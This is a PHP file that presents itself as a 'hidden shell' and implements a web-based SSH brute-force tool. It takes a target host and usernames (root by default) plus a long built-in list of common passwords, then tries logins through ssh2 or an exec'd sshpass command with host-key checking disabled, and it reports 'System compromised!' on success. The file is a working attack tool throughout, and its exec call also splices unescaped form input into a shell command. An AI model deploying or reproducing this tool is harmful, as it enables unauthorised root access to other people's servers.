<?php
/**
 * Root BRUTEFORCE TOOL
 * Kedaong Hidden Shell v1
 */

echo "<!DOCTYPE html>
<html>
<head>
    <title>Root Bruteforce Tool</title>
    <style>
        body {
            background-color: #0a0a0a;
            color: #00ff00;
            font-family: 'Courier New', monospace;
            margin: 0;
            padding: 20px;
        }
        .container {
            max-width: 900px;
            margin: 0 auto;
            background-color: #111;
            border: 1px solid #00ff00;
            border-radius: 10px;
            padding: 20px;
            box-shadow: 0 0 20px rgba(0,255,0,0.3);
        }
        .header {
            text-align: center;
            margin-bottom: 30px;
        }
        .header h1 {
            color: #00ff00;
            text-shadow: 0 0 10px #00ff00;
            margin: 0;
            font-size: 28px;
        }
        .form-table {
            width: 100%;
            border-collapse: collapse;
            margin-bottom: 20px;
        }
        .form-table td {
            padding: 10px;
            border: 1px solid #00ff00;
            background-color: #151515;
        }
        .inputz {
            width: 100%;
            background-color: #000;
            color: #00ff00;
            border: 1px solid #00ff00;
            padding: 8px;
            font-family: 'Courier New', monospace;
            resize: vertical;
        }
        .btn {
            background-color: #00ff00;
            color: #000;
            border: none;
            padding: 12px 24px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            border-radius: 5px;
            width: 100%;
            margin-top: 20px;
        }
        .btn:hover {
            background-color: #00cc00;
            box-shadow: 0 0 15px #00ff00;
        }
        .result {
            margin-top: 20px;
            padding: 15px;
            border: 1px solid #00ff00;
            background-color: #151515;
            border-radius: 5px;
        }
        .success {
            color: #00ff00;
            font-weight: bold;
        }
        .failed {
            color: #ff0000;
            font-weight: bold;
        }
        .attempt {
            margin: 5px 0;
            padding: 5px;
            border-radius: 3px;
        }
    </style>
</head>
<body>";

echo "<div class='container'>
    <div class='header'>
        <h1>+--==[ Root Bruteforce ]==--+</h1>
    </div>";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    handleBruteforce();
} else {
    showForm();
}

echo "</div></body></html>";

function showForm() {
    echo "<form method='POST'>
        <input name='page' type='hidden' value='find'>
        <table class='form-table'>
            <tr>
                <td><strong>Target Host:</strong></td>
                <td colspan='5'><input type='text' name='host' value='localhost' class='inputz'></td>
            </tr>
            <tr>
                <td><strong>Port:</strong></td>
                <td colspan='5'><input type='text' name='port' value='22' class='inputz'></td>
            </tr>
            <tr>
                <td><strong>User:</strong></td>
                <td colspan='5'><textarea cols='79' class='inputz' rows='3' name='usernames'>root</textarea></td>
            </tr>
            <tr>
                <td><strong>Pass:</strong></td>
                <td colspan='5'><textarea cols='79' class='inputz' rows='10' name='passwords'>root
admin
password
123456
root123
admin123
password123
toor
12345678
123456789
qwerty
linux
ubuntu
debian
centos
ssh
passw0rd
rootroot
adminadmin
1234567890
letmein
!@#!@#
!@#$$#@!
!@#$%^
!@#$%^&
!@#$%^&*(
@12345
P@ssw0rd
p@ssw0rd
@123456
@1234567
@12345678
@123456789
000000
0123123
0123456
0987654321
100000
10011001
100827092
101010
10101010
101010101
102030
10203040
111111
1111111
11111111
111111111
1111111111
1111114
11112222
1111989
111222
111222333
111333
112112
1121221
112233
11223344
113323
113355
114477
121121
121212
121212121
121314
121988
122333
123!@#
1231213
123123
123123123
123321
12341234
1234242
1234321
12344321
123454
123454321
1234554321
1234560
1234561
123456123
1234565
1234567
12345676
123456787
12345678910
1234567898
123456admin
123467
1234678
12346789
123467890
12348765
123567
123654
123654789
123789
123987
123abc
123admin
124578
131313
133242
134679
135135135
135790
142356789
142536
147147
147258
147258369
147852
147852369
1478963
159159
159357
159753
159753456
159951
171717
181818
191919
19216801
19921992
19951995
1q2w3e4r
1q2w3e4r5t
1q2w3e4r5t6y
1qaz2wsx
1qaz2wsx3edc
1qazxsw2
1qw23e
1qw23er45ty67u
1qwe299
21122112
212121
214221
221211
22221111
222222
2222222
22222222
222222222
222888
223344
223355
224466
232323
234234
234523
234567
2345678
23456789
234567890
242424
243432
246810
252525
258258
258456
271989
313131
321123
321321
321321321
321456
321654987
323232
332211
333333
3333333
33333333
333333333
334345
343434
345345
357951
3646542
369369
369852147
415263
420420
444444
4444444
44444444
444444444
445566
454545
456123
456321
456456
456654
456789
4815162342
4897798
51905190
5277804
531531531
555555
5555555
55555555
555555555
555655
567567
567890
576823
600555
654321
666666
6666666
66666666
666666666
66669999
666999
666999666
678678
696969
69696969
718293
753159
753951
7654321
777777
7777772000
7777777
77777777
777777777
784512
789321
789456
789654
789789
7897984
794613
8675309
87654321
888888
8888888
88888888
888888888
895623
9026888
9379992
968574
987456
987456321
987654
9876543
98765432
987654321
9876543210
987865
99990000
99996666
999999
9999999
99999999
999999999
abc123
abcabc
abcd1234
abcdef
acb123
adm1n1strator
adm1nistrator
admin@123
admin1
ADMIN1
admin12
admin1234
admin123456
admincp
administrator
anhyeuem
asdfasdf
asdqwe
asdqwe123
changeme
iloveyou
p@$$w0rd
P@$$w0rd
P@$$W0RD
P@$$word
P@$$WORD
P@SSW0RD
P@ssw0rd1
P@SSW0RD1
P@ssw0rd123
P@SSW0RD123
p@ssword
P@ssword
P@SSWORD
pass123
pass1234
passadmin
Passw0rd
Passw0rd1
passwd
Password
PASSword
PASSWORD
password1
Password1
password12
password1234
password12345
password123456
password1234567
password12345678
password123456789
q1w2e3r4
qw1234er
qwaszx
qwe123
qwe321
qwe456
qweasd
qweasdzxc
Qweasdzxc
qwedsa
qweewq
qweqwe
qwer12
qwer123
qwerasdf
qwert1
qwert1234
Qwerty
QWERTY
QWERTY!
qwerty1
qwerty12
qwerty123
qwerty123 
qwerty1234
qwerty1234 
qwertyasdfg
r00t123
s3cret
s3cret123
test123
Test123</textarea></td>
            </tr>
        </table>
        <button type='submit' class='btn'>🚀 START BRUTEFORCE</button>
    </form>";
}

function handleBruteforce() {
    $ssh_host = $_POST['host'] ?? 'localhost';
    $ssh_port = $_POST['port'] ?? 22;
    $usernames = explode("\n", $_POST['usernames'] ?? 'root');
    $passwords = explode("\n", $_POST['passwords'] ?? '');
    $timeout = 5;

    echo "<div class='result'>";
    echo "<h3>🔧 Attack Configuration:</h3>";
    echo "Target: <strong>$ssh_host</strong><br>";
    echo "Port: <strong>$ssh_port</strong><br>";
    echo "Usernames: <strong>" . count($usernames) . "</strong><br>";
    echo "Passwords: <strong>" . count($passwords) . "</strong><br>";
    echo "Timeout: <strong>{$timeout}s</strong><br><br>";

    echo "<h3>⚡ Attack Progress:</h3>";
    echo "<div style='max-height: 300px; overflow-y: auto;'>";

    $success = false;
    $found_credentials = null;

    foreach ($usernames as $ssh_user) {
        $ssh_user = trim($ssh_user);
        if (empty($ssh_user)) continue;

        foreach ($passwords as $password) {
            $password = trim($password);
            if (empty($password)) continue;

            echo "<div class='attempt'>";
            echo "Trying: <strong>$ssh_user</strong> : <strong>$password</strong>... ";
            flush();

            try {
                $start_time = microtime(true);
                $result = testSSHLogin($ssh_host, $ssh_port, $ssh_user, $password, $timeout);
                $end_time = microtime(true);
                $response_time = round(($end_time - $start_time) * 1000, 2);

                if ($result) {
                    echo "<span class='success'>✅ SUCCESS! ({$response_time}ms)</span>";
                    $success = true;
                    $found_credentials = "User: $ssh_user | Password: $password";
                    break 2;
                } else {
                    echo "<span class='failed'>❌ FAILED ({$response_time}ms)</span>";
                }
            } catch (Exception $e) {
                echo "<span class='failed'>❌ ERROR: " . $e->getMessage() . "</span>";
            }
            echo "</div>";
        }
    }

    echo "</div><br>";

    echo "<h3>📊 Results:</h3>";
    if ($success) {
        echo "<div class='success'>";
        echo "🎉 BRUTEFORCE SUCCESSFUL!<br>";
        echo "🔓 CREDENTIALS FOUND: $found_credentials<br>";
        echo "💀 System compromised!</div>";
    } else {
        echo "<div class='failed'>";
        echo "😈 BRUTEFORCE FAILED!<br>";
        echo "🔒 No valid credentials found<br>";
        echo "⚠️ Try different wordlist</div>";
    }

    echo "<br><strong>Finished:</strong> " . date('Y-m-d H:i:s');
    echo "</div>";

    // Show form again for new attack
    echo "<br><hr><br>";
    showForm();
}

function testSSHLogin($host, $port, $user, $password, $timeout) {
    if (function_exists('ssh2_connect')) {
        $connection = @ssh2_connect($host, $port, [], ['timeout' => $timeout]);
        if (!$connection) return false;
        
        $result = @ssh2_auth_password($connection, $user, $password);
        @ssh2_disconnect($connection);
        return $result;
    }
    
    if (function_exists('exec')) {
        $cmd = "timeout $timeout sshpass -p '$password' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=$timeout $user@$host 'echo connected' 2>/dev/null";
        $output = [];
        $return_var = 0;
        @exec($cmd, $output, $return_var);
        return $return_var === 0;
    }
    
    return false;
}
?>
